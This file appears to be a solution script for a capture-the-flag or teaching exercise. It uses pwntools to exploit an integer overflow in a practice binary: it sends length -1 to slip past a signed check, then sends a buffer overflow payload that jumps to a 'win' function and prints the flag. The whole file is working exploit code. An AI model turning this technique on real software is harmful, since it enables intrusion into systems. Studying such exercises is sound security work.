"""07 Integer overflow: `int len` is checked with `len > 64`, then passed to read() as size_t. -1 passes."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import p64, ROP

elf, path, _ = chall("07")
show("protections", protections(elf))
off = buffer_offset(path)
step("Send length -1: signed check (-1 <= 64) passes; read() receives (size_t)-1")
payload = b"A" * off + p64(ROP(elf).find_gadget(["ret"])[0]) + p64(elf.symbols["win"])
_, io = start("07")
io.sendlineafter(b"64)? ", b"-1")
io.recvuntil(b"bytes: ")
io.send(payload)
io.shutdown("send")                     # read() returns when the input ends
out = io.recvall(timeout=3)
show("program output", out)
done(find_flag(out))
